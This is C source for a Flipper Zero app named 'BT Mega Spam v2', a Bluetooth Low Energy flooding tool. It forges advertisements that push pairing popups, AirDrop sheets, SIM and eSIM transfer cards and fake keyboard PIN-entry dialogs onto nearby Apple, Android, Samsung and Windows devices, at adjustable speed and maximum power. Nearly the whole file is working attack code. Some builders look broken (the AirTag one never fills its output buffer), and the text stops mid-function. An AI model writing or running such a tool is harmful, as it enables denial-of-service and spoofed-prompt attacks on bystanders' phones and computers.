/* BT Mega Spam v2 - aggressive multi-target BLE flood.
 * Fixes: Vision Pro visibility, HomePod, all devices, raw speed.
 */

#include <furi.h>
#include <furi_hal.h>
#include <furi_hal_bt.h>
#include <furi_hal_power.h>
#include <furi_hal_random.h>
#include <extra_beacon.h>
#include <gui/gui.h>
#include <notification/notification.h>
#include <notification/notification_messages.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>

#define TAG "BtMegaSpam"
#define SPAM_MAX_PACKET 31
#define SPAM_MODE_COUNT 48
#define INTENSITY_COUNT 6
#define POPUP_MODEL 0x0E

/* Hold times per packet type in ms */
#define HOLD_AIRDROP    600
#define HOLD_NEARBY     700
#define HOLD_PAIR       650
#define HOLD_HANDOFF    500
#define HOLD_FINDMY     550
#define HOLD_NAMEFLOOD  400
#define HOLD_SINK       300

typedef enum {
    ModeKindPair,
    ModeKindNearby,
    ModeKindFastPair,
    ModeKindEasySetup,
    ModeKindSwiftPair,
    ModeKindFindMy,
    ModeKindNameFlood,
    ModeKindAirdrop,
    ModeKindHandoff,
    ModeKindHomePod,
    ModeKindVisionPro,
    ModeKindAppleWatch,
    ModeKindAppleTV,
    ModeKindAirTag,
    ModeKindKeyboard,
    ModeKindMagicMouse,
    ModeKindTrackpad,
    ModeKindCarPlay,
    ModeKindAirplay,
    ModeKindNumTransfer,
    ModeKindNumTransferAndroid,
    ModeKindKbdConnect,
    ModeKindKbdPin,
    ModeKindSink,
} ModeKind;

typedef struct {
    const char* name;
    ModeKind kind;
    uint8_t param;
    uint8_t trail;
} SpamMode;

static const SpamMode modes[SPAM_MODE_COUNT] = {
    /* 0 */ {"ALL / SINK",           ModeKindSink,        0x00, 0x00},
    /* AirPods */
    {"AirPods Pro 2",        ModeKindPair,      0x14, 0x07},
    {"AirPods Pro",         ModeKindPair,      0x0E, 0x07},
    {"AirPods 3",           ModeKindPair,      0x13, 0x07},
    {"AirPods 2",           ModeKindPair,      0x0F, 0x07},
    {"AirPods Max",         ModeKindPair,      0x0A, 0x07},
    {"Powerbeats Pro",      ModeKindPair,      0x0B, 0x07},
    {"Beats Fit Pro",       ModeKindPair,      0x12, 0x07},
    {"Beats Studio Buds",   ModeKindPair,      0x11, 0x07},
    {"Beats Flex",          ModeKindPair,      0x10, 0x07},
    /* Vision Pro - uses AirDrop + Nearby + Handoff combo */
    {"Vision Pro",          ModeKindVisionPro, 0x0E, 0x10},
    {"Vision Pro AirDrop",  ModeKindAirdrop,   0x00, 0x10},
    {"Vision Pro Handoff",  ModeKindHandoff,   0x00, 0x00},
    /* HomePod */
    {"HomePod Mini",        ModeKindHomePod,   0x18, 0x00},
    {"HomePod",             ModeKindHomePod,   0x19, 0x00},
    {"HomePod Setup",       ModeKindNearby,    0x0B, 0x10},
    /* Apple TV */
    {"Apple TV 4K",         ModeKindAppleTV,   0x27, 0x10},
    {"Apple TV Setup",      ModeKindNearby,    0x01, 0x10},
    {"Apple TV Pair",       ModeKindNearby,    0x06, 0x10},
    {"Apple TV New User",   ModeKindNearby,    0x20, 0x10},
    {"Apple TV AppleID",    ModeKindNearby,    0x2B, 0x10},
    {"Apple TV Audio",      ModeKindNearby,    0x2F, 0x10},
    {"Apple TV Color",      ModeKindNearby,    0x31, 0x10},
    /* iPhone / iPad */
    {"iPhone 16 Pro",       ModeKindNearby,    0x09, 0x00},
    {"iPhone Setup",        ModeKindNearby,    0x02, 0x00},
    {"iPad Pro",            ModeKindNearby,    0x16, 0x10},
    {"Transfer Number",     ModeKindNearby,    0x02, 0x00},
    /* Apple Watch */
    {"Apple Watch Ultra",   ModeKindAppleWatch, 0x0D, 0x00},
    {"Apple Watch",         ModeKindAppleWatch, 0x0C, 0x00},
    /* AirTag / FindMy */
    {"AirTag",              ModeKindAirTag,    0x12, 0x00},
    {"FindMy Network",      ModeKindFindMy,    0x10, 0x00},
    /* Peripherals */
    {"Magic Keyboard",      ModeKindKeyboard,  0x00, 0x00},
    {"Magic Mouse",         ModeKindMagicMouse, 0x00, 0x00},
    {"Magic Trackpad",      ModeKindTrackpad,  0x00, 0x00},
    {"CarPlay",             ModeKindCarPlay,   0x00, 0x00},
    {"AirPlay TV",          ModeKindAirplay,   0x00, 0x00},
    /* Number Transfer - popup "Move to iPhone" like AirPods */
    {"Move to iPhone",      ModeKindNumTransfer,      0x07, 0x00},
    {"Move to Android",     ModeKindNumTransferAndroid, 0x08, 0x00},
    {"SIM Transfer",        ModeKindNumTransfer,      0x03, 0x00},
    {"eSIM Switch",         ModeKindNumTransfer,      0x04, 0x00},
    /* Keyboard connect notifications */
    {"Kbd Connect Prompt",  ModeKindKbdConnect,       0x00, 0x00},
    {"Kbd PIN Request",     ModeKindKbdPin,           0x00, 0x00},
    /* Android / Windows */
    {"Android FastPair",    ModeKindFastPair,  0x00, 0x00},
    {"Samsung Buds",        ModeKindEasySetup, 0x0E, 0x00},
    {"Samsung Watch",       ModeKindEasySetup, 0x0F, 0x00},
    {"Windows SwiftPair",   ModeKindSwiftPair, 0x00, 0x00},
    {"Name Flood",          ModeKindNameFlood, 0x00, 0x00},
};

static const char* flood_names[] = {
    "AirPods Pro", "Galaxy Buds", "Free WiFi", "Samsung TV", "JBL Flip 6",
    "Pixel Buds", "Tesla Model 3", "Mi Band 8", "Sony WH-1000XM5",
    "Xbox Controller", "Tile Mate", "SmartTag2", "Vision Pro", "HomePod",
    "Apple TV", "Magic Keyboard", "AirTag", "iPad Pro", "Apple Watch",
};

static const char* intensity_labels[INTENSITY_COUNT] = {
    "SOFT", "NORMAL", "HARD", "TURBO", "INSANE", "MAXIMUM"};
/* Inter-packet gap in ms - lower = faster flood */
static const uint16_t intensity_ms[INTENSITY_COUNT] = {300, 150, 60, 25, 10, 3};

static const struct {
    const char* label;
    GapAdvPowerLevelInd level;
} powers[] = {
    {"MAX", GapAdvPowerLevel_6dBm},
    {"+4",  GapAdvPowerLevel_4dBm},
    {"0",   GapAdvPowerLevel_0dBm},
};
#define POWER_COUNT COUNT_OF(powers)

/* ---------- packet builders ---------- */

/* Apple Pair packet - triggers pairing popup */
static uint8_t build_pair(uint8_t prefix, uint8_t model, uint8_t* out) {
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x07, 0x0E,
        0x20, 0x75, 0xAA, 0x30, 0x01, 0x00, 0x00, 0x45,
        0x12, 0x12, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    static const uint8_t statuses[] = {0x55, 0x75, 0xAA, 0xFF};
    memcpy(out, base, sizeof(base));
    out[6]  = prefix;
    out[7]  = model;
    out[9]  = statuses[furi_hal_random_get() % COUNT_OF(statuses)];
    /* Rotate device address bytes for variety */
    furi_hal_random_fill_buf(&out[10], 6);
    return sizeof(base);
}

/* Nearby Action packet (0x2A type) - triggers "Device Nearby" banner */
static uint8_t build_nearby(uint8_t action, uint8_t trail, uint8_t* out) {
    static const uint8_t base[23] = {
        0x16, 0xFF, 0x4C, 0x00, 0x04, 0x04, 0x2A, 0x00,
        0x00, 0x00, 0x0F, 0x05, 0xC1, 0x09, 0x60, 0x4C,
        0x95, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[13] = action;
    out[19] = trail;
    furi_hal_random_fill_buf(&out[10], 3);
    return sizeof(base);
}

/* AirDrop broadcast - UUID 0x004C00050101 type, triggers AirDrop sheet */
static uint8_t build_airdrop(uint8_t param, uint8_t* out) {
    /* AD Structure: len=29, type=0xFF (manufacturer), Apple ID=0x004C, sub=0x05 */
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x05, 0x01, 0x00,
        0x1A, 0x11, 0x07, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[9] = param;
    furi_hal_random_fill_buf(&out[10], 21);
    return sizeof(base);
}

/* Handoff packet - UUID 0x004C0008, triggers "Continue on iPhone" */
static uint8_t build_handoff(uint8_t* out) {
    uint8_t mac[6];
    furi_hal_random_fill_buf(mac, 6);
    static const uint8_t base[26] = {
        0x19, 0xFF, 0x4C, 0x00, 0x08, 0x01, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    /* Insert random MAC-like bytes */
    memcpy(&out[8], mac, 6);
    out[14] = 0x03; /* device class hint */
    return sizeof(base);
}

/* HomePod - uses Nearby Action with setup subtypes 0x18/0x19 */
static uint8_t build_homepod(uint8_t subtype, uint8_t* out) {
    /* Apple HomeKit / HomePod discovery packet */
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x04, 0x04, 0x2A, 0x00,
        0x00, 0x00, 0x0F, 0x05, 0xC1, 0x09, 0x60, 0x4C,
        0x95, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[13] = subtype;
    out[19] = 0x10;
    furi_hal_random_fill_buf(&out[20], 8);
    return sizeof(base);
}

/* Vision Pro - combines AirDrop trigger with nearby action 0x0E */
static uint8_t build_vision_pro(uint8_t param, uint8_t trail, uint8_t* out) {
    /* Use the AirDrop UUID but with Vision Pro proximity trigger bytes */
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x05, 0x01, 0x00,
        0x1A, 0x11, 0x07, 0x0E, 0x20, 0x75, 0xAA,
        0x30, 0x01, 0x00, 0x00, 0x45, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[10] = param;
    out[19] = trail;
    furi_hal_random_fill_buf(&out[20], 8);
    return sizeof(base);
}

/* Apple Watch - nearby with watch action codes */
static uint8_t build_apple_watch(uint8_t action, uint8_t* out) {
    static const uint8_t base[23] = {
        0x16, 0xFF, 0x4C, 0x00, 0x04, 0x04, 0x2A, 0x00,
        0x00, 0x00, 0x0F, 0x05, 0xC1, 0x09, 0x60, 0x4C,
        0x95, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[13] = action;
    out[19] = 0x00;
    furi_hal_random_fill_buf(&out[10], 4);
    return sizeof(base);
}

/* Apple TV - nearby action with TV subtypes */
static uint8_t build_apple_tv(uint8_t subtype, uint8_t trail, uint8_t* out) {
    static const uint8_t base[23] = {
        0x16, 0xFF, 0x4C, 0x00, 0x04, 0x04, 0x2A, 0x00,
        0x00, 0x00, 0x0F, 0x05, 0xC1, 0x09, 0x60, 0x4C,
        0x95, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[13] = subtype;
    out[19] = trail;
    furi_hal_random_fill_buf(&out[10], 4);
    return sizeof(base);
}

/* AirTag - FindMy network packet */
static uint8_t build_airtag(uint8_t status, uint8_t* out) {
    /* AirTag type 0x12 FindMy */
    uint8_t pkt[31];
    uint8_t key[16];
    furi_hal_random_fill_buf(key, 16);
    uint8_t i = 0;
    pkt[i++] = 0x1E; /* len 30 */
    pkt[i++] = 0xFF; /* manufacturer specific */
    pkt[i++] = 0x4C; /* Apple */
    pkt[i++] = 0x00;
    pkt[i++] = 0x12; /* subtype FindMy */
    pkt[i++] = 0x12; /* AirTag */
    pkt[i++] = status;
    memcpy(&pkt[i], key, 16);
    i += 16;
    /* Rotating payload tail */
    uint8_t tail[14];
    furi_hal_random_fill_buf(tail, sizeof(tail));
    memcpy(&pkt[i], tail, sizeof(tail));
    return 31;
}

/* Magic Keyboard / Mouse / Trackpad - HID over BR/EDR proximity */
static uint8_t build_hid_device(uint8_t dev_type, uint8_t* out) {
    /* Apple HID discovery: type 0xFF, Apple ID 0x004C, subtype varies */
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x0A, 0x02,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[5] = dev_type; /* 0x80 keyboard, 0x81 mouse, 0x82 trackpad */
    furi_hal_random_fill_buf(&out[6], 20);
    return sizeof(base);
}

/* CarPlay wireless - Apple CarPlay discovery packet */
static uint8_t build_carplay(uint8_t* out) {
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x0C, 0x01,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    furi_hal_random_fill_buf(&out[6], 25);
    return sizeof(base);
}

/* AirPlay - screen mirror discovery */
static uint8_t build_airplay(uint8_t* out) {
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x0B, 0x01,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    furi_hal_random_fill_buf(&out[6], 25);
    return sizeof(base);
}

static uint8_t build_fastpair(uint8_t* out) {
    uint8_t model[3];
    furi_hal_random_fill_buf(model, sizeof(model));
    const uint8_t pkt[12] = {
        0x03, 0x03, 0x2C, 0xFE,
        0x06, 0x16, 0x2C, 0xFE,
        model[0], model[1], model[2], 0x00,
    };
    memcpy(out, pkt, sizeof(pkt));
    return sizeof(pkt);
}

static uint8_t build_easysetup(uint8_t role, uint8_t* out) {
    uint8_t pkt[28] = {
        0x1B, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00,
        0x01, 0x01, 0xFF, 0x00, 0x00, 0x43, 0x02, role,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00,
    };
    furi_hal_random_fill_buf(&pkt[16], 4);
    memcpy(out, pkt, sizeof(pkt));
    return sizeof(pkt);
}

static uint8_t build_swiftpair(uint8_t* out) {
    static const char* names[] = {"Flip", "AirPods", "MX Keys", "Xbox Pad", "Surface", "Pixel"};
    const char* n = names[furi_hal_random_get() % COUNT_OF(names)];
    uint8_t nl = (uint8_t)strlen(n);
    uint8_t i = 0;
    out[i++] = 0x03;
    out[i++] = 0x03;
    out[i++] = 0x53;
    out[i++] = 0xFE;
    out[i++] = (uint8_t)(nl + 5);
    out[i++] = 0x16;
    out[i++] = 0x53;
    out[i++] = 0xFE;
    out[i++] = 0x01;
    out[i++] = 0x06;
    memcpy(&out[i], n, nl);
    i += nl;
    return i;
}

static uint8_t build_findmy(uint8_t status, uint8_t* out) {
    const uint8_t head[8] = {0x1E, 0xFF, 0x4C, 0x00, 0x12, 0x19, 0x10, status};
    memcpy(out, head, sizeof(head));
    furi_hal_random_fill_buf(&out[8], SPAM_MAX_PACKET - 8);
    return SPAM_MAX_PACKET;
}

/* Number Transfer - "Move to iPhone" popup.
 * Uses Apple Continuity/Quick Start transition packet (subtype 0x07) which
 * triggers the same card that AirPods use during device handover.
 * param: 0x03=SIM, 0x04=eSIM, 0x07=iPhone, 0x08=Android */
static uint8_t build_num_transfer(uint8_t param, uint8_t* out) {
    /* Apple Quick Start / number transfer advertisement.
     * Apple ID 0x004C, subtype 0x07 = Continuity Transfer.
     * Triggers "Set Up New iPhone" / "Move to iPhone" card. */
    uint8_t mac[6];
    furi_hal_random_fill_buf(mac, 6);
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x07,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[5]  = 0x07; /* Continuity transfer subtype */
    out[6]  = param; /* transfer type: iPhone/SIM/eSIM/Android */
    out[7]  = 0x01; /* transfer ready flag */
    /* Embed random MAC to make each packet look like a different device */
    memcpy(&out[8], mac, 6);
    /* Random session token */
    furi_hal_random_fill_buf(&out[14], 14);
    return sizeof(base);
}

/* Keyboard connection prompt.
 * Triggers "Bluetooth Devices" -> "Magic Keyboard" connect card on iOS/macOS.
 * Uses Apple HID accessory advertisement (subtype 0x52). */
static uint8_t build_kbd_connect(uint8_t* out) {
    uint8_t mac[6];
    furi_hal_random_fill_buf(mac, 6);
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x52, 0x01,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[5] = 0x01; /* HID connectable */
    memcpy(&out[6], mac, 6);
    /* Keyboard class hint */
    out[12] = 0x40;
    out[13] = 0x80; /* HID keyboard subclass */
    furi_hal_random_fill_buf(&out[14], 17);
    return sizeof(base);
}

/* Keyboard PIN request.
 * Triggers "Enter pairing code" dialog on the target device. */
static uint8_t build_kbd_pin(uint8_t* out) {
    uint8_t mac[6];
    furi_hal_random_fill_buf(mac, 6);
    /* Apple HID pairing request - subtype 0x53 */
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x53, 0x01,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[5] = 0x01; /* pairing request */
    memcpy(&out[6], mac, 6);
    out[12] = 0x40;
    out[13] = 0x80;
    /* PIN length hint = 6 digits */
    out[14] = 0x06;
    furi_hal_random_fill_buf(&out[15], 16);
    return sizeof(base);
}

static uint8_t build_nameflood(uint8_t* out) {
    const char* n = flood_names[furi_hal_random_get() % COUNT_OF(flood_names)];
    uint8_t nl = (uint8_t)strlen(n);
    if(nl > 26) nl = 26;
    uint8_t i = 0;
    out[i++] = 0x02;
    out[i++] = 0x01;
    out[i++] = 0x06;
    out[i++] = (uint8_t)(nl + 1);
    out[i++] = 0x09;
    memcpy(&out[i], n, nl);
    i += nl;
    return i;
}

static uint8_t payload_build(uint8_t mode_index, uint8_t* out) {
    if(mode_index >= SPAM_MODE_COUNT) mode_index = 0;
    const SpamMode* m = &modes[mode_index];

    switch(m->kind) {
    case ModeKindPair:
        return build_pair(m->trail ? m->trail : 0x07, m->param, out);
    case ModeKindNearby:
        return build_nearby(m->param, m->trail, out);
    case ModeKindFastPair:
        return build_fastpair(out);
    case ModeKindEasySetup:
        return build_easysetup(m->param, out);
    case ModeKindSwiftPair:
        return build_swiftpair(out);
    case ModeKindFindMy:
        return build_findmy(m->param, out);
    case ModeKindNameFlood:
        return build_nameflood(out);
    case ModeKindAirdrop:
        return build_airdrop(m->param, out);
    case ModeKindHandoff:
        return build_handoff(out);
    case ModeKindHomePod:
        return build_homepod(m->param, out);
    case ModeKindVisionPro:
        return build_vision_pro(m->param, m->trail, out);
    case ModeKindAppleWatch:
        return build_apple_watch(m->param, out);
    case ModeKindAppleTV:
        return build_apple_tv(m->param, m->trail, out);
    case ModeKindAirTag:
        return build_airtag(m->param, out);
    case ModeKindKeyboard:
        return build_hid_device(0x80, out);
    case ModeKindMagicMouse:
        return build_hid_device(0x81, out);
    case ModeKindTrackpad:
        return build_hid_device(0x82, out);
    case ModeKindCarPlay:
        return build_carplay(out);
    case ModeKindAirplay:
        return build_airplay(out);
    case ModeKindNumTransfer:
    case ModeKindNumTransferAndroid:
        return build_num_transfer(m->param, out);
    case ModeKindKbdConnect:
        return build_kbd_connect(out);
    case ModeKindKbdPin:
        return build_kbd_pin(out);
    case ModeKindSink:
    default: {
        /* Pick a random mode excluding SINK itself */
        uint8_t pick = 1 + (uint8_t)(furi_hal_random_get() % (SPAM_MODE_COUNT - 1));
        return payload_build(pick, out);
    }
    }
}

static uint16_t mode_hold_ms(uint8_t mode_index) {
    switch(modes[mode_index].kind) {
    case ModeKindAirdrop:   return HOLD_AIRDROP;
    case ModeKindNearby:    return HOLD_NEARBY;
    case ModeKindPair:      return HOLD_PAIR;
    case ModeKindHandoff:   return HOLD_HANDOFF;
    case ModeKindFindMy:
    case ModeKindAirTag:    return HOLD_FINDMY;
    case ModeKindNameFlood: return HOLD_NAMEFLOOD;
    case ModeKindNumTransfer:
    case ModeKindNumTransferAndroid: return HOLD_HANDOFF;
    case ModeKindKbdConnect:
    case ModeKindKbdPin:    return HOLD_PAIR;
    case ModeKindSink:      return HOLD_SINK;
    default:                return HOLD_PAIR;
    }
}

/* ---------- state ---------- */

typedef struct {
    Gui*            gui;
    ViewPort*       view_port;
    FuriTimer*      anim_timer;
    FuriThread*     thread;
    FuriMutex*      mutex;
    NotificationApp* notification;

    GapExtraBeaconConfig base_config;

    volatile bool   running;
    volatile bool   exiting;
    bool            radio_ok;
    uint8_t         mode;
    uint8_t         intensity;
    uint8_t         power;
    uint32_t        sent;
    uint32_t        start_tick;
    uint8_t         phase;
} SpamApp;

/* ---------- drawing ---------- */

static void draw_text_fit(
    Canvas* canvas,
    uint8_t x,
    uint8_t y,
    const char* str,
    uint8_t max_w,
    Font font) {
    if(!str) return;
    canvas_set_font(canvas, font);
    if(canvas_string_width(canvas, str) <= max_w) {
        canvas_draw_str(canvas, x, y, str);
        return;
    }
    char buf[24];
    size_t len = strlen(str);
    if(len > sizeof(buf) - 1) len = sizeof(buf) - 1;
    memcpy(buf, str, len);
    buf[len] = 0;
    while(len > 0 && canvas_string_width(canvas, buf) > max_w) {
        len--;
        buf[len] = 0;
    }
    canvas_draw_str(canvas, x, y, buf);
}

static void draw_bt_rune(Canvas* canvas, uint8_t cx, uint8_t cy) {
    canvas_draw_line(canvas, cx, cy - 7, cx, cy + 7);
    canvas_draw_line(canvas, cx, cy - 7, cx + 4, cy - 3);
    canvas_draw_line(canvas, cx + 4, cy - 3, cx - 4, cy + 3);
    canvas_draw_line(canvas, cx, cy + 7, cx + 4, cy + 3);
    canvas_draw_line(canvas, cx + 4, cy + 3, cx - 4, cy - 3);
}

static void draw_waves(Canvas* canvas, uint8_t cx, uint8_t cy, uint8_t phase) {
    for(uint8_t i = 0; i < 3; i++) {
        uint8_t r = 9 + ((phase + i * 5) % 15);
        canvas_draw_circle(canvas, cx, cy, r);
    }
}

static void draw_battery(Canvas* canvas, uint8_t pct) {
    canvas_draw_frame(canvas, 112, 2, 13, 8);
    canvas_draw_box(canvas, 125, 4, 2, 4);
    uint8_t fill = (uint8_t)((pct * 9) / 100);
    if(fill) canvas_draw_box(canvas, 113, 3, fill, 6);
}

static void draw_bars(Canvas* canvas, uint8_t x, uint8_t y, uint8_t level) {
    for(uint8_t i = 0; i < INTENSITY_COUNT; i++) {
        uint8_t h = 3 + i * 2;
        if(i < level + 1) {
            canvas_draw_box(canvas, x + i * 4, y - h, 3, h);
        } else {
            canvas_draw_frame(canvas, x + i * 4, y - h, 3, h);
        }
    }
}

static void draw_callback(Canvas* canvas, void* ctx) {
    SpamApp* app = ctx;
    furi_mutex_acquire(app->mutex, FuriWaitForever);

    bool     running    = app->running;
    bool     radio_ok   = app->radio_ok;
    uint8_t  mode       = app->mode;
    uint8_t  intensity  = app->intensity;
    uint8_t  power      = app->power;
    uint8_t  phase      = app->phase;
    uint32_t sent       = app->sent;
    uint32_t start_tick = app->start_tick;
    if(mode >= SPAM_MODE_COUNT)      mode = 0;
    if(intensity >= INTENSITY_COUNT) intensity = 0;
    if(power >= POWER_COUNT)         power = 0;

    canvas_set_color(canvas, ColorWhite);
    canvas_draw_box(canvas, 0, 0, 128, 64);

    canvas_set_color(canvas, ColorBlack);
    canvas_draw_box(canvas, 0, 0, 128, 12);
    canvas_set_color(canvas, ColorWhite);
    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str(canvas, 3, 10, "BT MEGA SPAM v2");
    draw_battery(canvas, furi_hal_power_get_pct());
    canvas_set_color(canvas, ColorBlack);

    if(running) draw_waves(canvas, 16, 26, phase);
    draw_bt_rune(canvas, 16, 26);
    if(running) {
        canvas_draw_disc(canvas, 16, 26, 2);
    } else {
        canvas_invert_color(canvas);
        canvas_draw_disc(canvas, 16, 26, 2);
        canvas_invert_color(canvas);
    }

    draw_text_fit(canvas, 32, 23, modes[mode].name, 78, FontPrimary);

    char idx[12];
    snprintf(idx, sizeof(idx), "%02u/%02u", mode + 1, SPAM_MODE_COUNT);
    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str_aligned(canvas, 126, 33, AlignRight, AlignBottom, idx);

    draw_bars(canvas, 34, 35, intensity);
    draw_text_fit(canvas, 56, 33, intensity_labels[intensity], 36, FontSecondary);

    canvas_draw_line(canvas, 3, 38, 125, 38);

    char line[40];
    if(!radio_ok) {
        snprintf(line, sizeof(line), "BT OFF - enable in settings");
    } else {
        uint32_t pps = 0;
        if(running && start_tick) {
            uint32_t dt = (furi_get_tick() - start_tick) / 1000;
            if(dt > 0) pps = sent / dt;
        }
        snprintf(line, sizeof(line), "TX %s  %lup/s", powers[power].label, (unsigned long)pps);
    }
    draw_text_fit(canvas, 3, 47, line, 122, FontSecondary);

    canvas_set_font(canvas, FontSecondary);
    canvas_draw_str(canvas, 3, 62, "< mode");
    canvas_draw_str_aligned(canvas, 64, 62, AlignCenter, AlignBottom, running ? "STOP" : "START");
    canvas_draw_str_aligned(canvas, 125, 62, AlignRight, AlignBottom, "mode >");

    furi_mutex_release(app->mutex);
}

/* ---------- radio ---------- */

static void make_random_address(uint8_t* addr) {
    furi_hal_random_fill_buf(addr, 6);
    /* Static random address: top two bits set to 11 */
    addr[5] |= 0xC0;
}

static bool beacon_send(GapExtraBeaconConfig* cfg, const uint8_t* packet, uint8_t len) {
    if(furi_hal_bt_extra_beacon_is_active()) {
        furi_hal_bt_extra_beacon_stop();
    }
    if(!furi_hal_bt_extra_beacon_set_config(cfg)) {
        furi_hal_bt_extra_beacon_stop();
        furi_delay_ms(1);
        if(!furi_hal_bt_extra_beacon_set_config(cfg)) return false;
    }
    if(!furi_hal_bt_extra_beacon_set_data(packet, len)) return false;
    return furi_hal_bt_extra_beacon_start();
}

static int32_t spam_thread(void* ctx) {
    SpamApp* app = ctx;
    uint8_t packet[SPAM_MAX_PACKET];
    GapExtraBeaconConfig cfg = app->base_config;
    uint8_t  len      = 0;
    uint32_t rebuild_at = 0;
    bool     built    = false;
    uint32_t fails    = 0;

    while(app->running) {
        uint8_t intensity = app->intensity;
        if(intensity >= INTENSITY_COUNT) intensity = 0;
        uint16_t gap = intensity_ms[intensity];

        furi_mutex_acquire(app->mutex, FuriWaitForever);
        uint8_t mode  = app->mode;
        uint8_t power = app->power;
        furi_mutex_release(app->mutex);
        if(mode >= SPAM_MODE_COUNT) mode = 0;
        if(power >= POWER_COUNT)    power = 0;

        cfg.adv_power_level    = powers[power].level;
        cfg.min_adv_interval_ms = 20;
        cfg.max_adv_interval_ms = 20;

        uint32_t now = furi_get_tick();

        /* Rebuild packet: random MAC each hold-window for Apple targets,
           fresh payload for sink mode */
        bool is_sink = (modes[mode].kind == ModeKindSink);
        if(!built || now >= rebuild_at || is_sink) {
            make_random_address(cfg.address);
            len = payload_build(mode, packet);
            built      = true;
            rebuild_at = now + mode_hold_ms(mode);
        }

        if(beacon_send(&cfg, packet, len)) {
            fails = 0;
            furi_mutex_acquire(app->mutex, FuriWaitForever);
            app->sent++;
            furi_mutex_release(app->mutex);
        } else {
            fails++;
            if(fails > 10) {
                furi_delay_ms(30);
                fails = 0;
                built = false;
            }
        }

        /* Wait for the inter-packet gap, wake immediately if stopped */
        furi_thread_flags_wait(1, FuriFlagWaitAny, gap);
        furi_hal_bt_extra_beacon_stop();
    }

    return 0;
}

/* ---------- control ---------- */

static void start_spam(SpamApp* app) {
    if(app->running) return;
    if(!app->radio_ok) {
        notification_message(app->notification, &sequence_single_vibro);
        return;
    }
    app->sent       = 0;
    app->start_tick = furi_get_tick();
    app->running    = true;
    app->thread     = furi_thread_alloc_ex("BtMegaSpam", 4096, spam_thread, app);
    furi_thread_start(app->thread);
    notification_message(app->notification, &sequence_display_backlight_enforce_on);
    notification_message(app->notification, &sequence_blink_start_cyan);
}

static void stop_spam(SpamApp* app) {
    if(!app->running) return;
    app->running = false;
    if(app->thread) {
        furi_thread_flags_set(furi_thread_get_id(app->thread), 1);
        furi_thread_join(app->thread);
        furi_thread_free(app->thread);
        app->thread = NULL;
    }
    if(furi_hal_bt_extra_beacon_is_active()) furi_hal_bt_extra_beacon_stop();
    notification_message(app->notification, &sequence_blink_stop);
    notification_message(app->notification, &sequence_display_backlight_enforce_auto);
}

static void restart_spam(SpamApp* app) {
    bool was_running = app->running;
    stop_spam(app);
    if(was_running) start_spam(app);
}

static void input_callback(InputEvent* event, void* ctx) {
    SpamApp* app = ctx;
    bool     changed      = true;
    bool     need_restart = false;

    furi_mutex_acquire(app->mutex, FuriWaitForever);

    switch(event->type) {
    case InputTypeShort:
        switch(event->key) {
        case InputKeyOk:
            if(app->running) {
                furi_mutex_release(app->mutex);
                stop_spam(app);
                view_port_update(app->view_port);
                return;
            }
            start_spam(app);
            break;
        case InputKeyLeft:
            app->mode = (app->mode + SPAM_MODE_COUNT - 1) % SPAM_MODE_COUNT;
            need_restart = true;
            break;
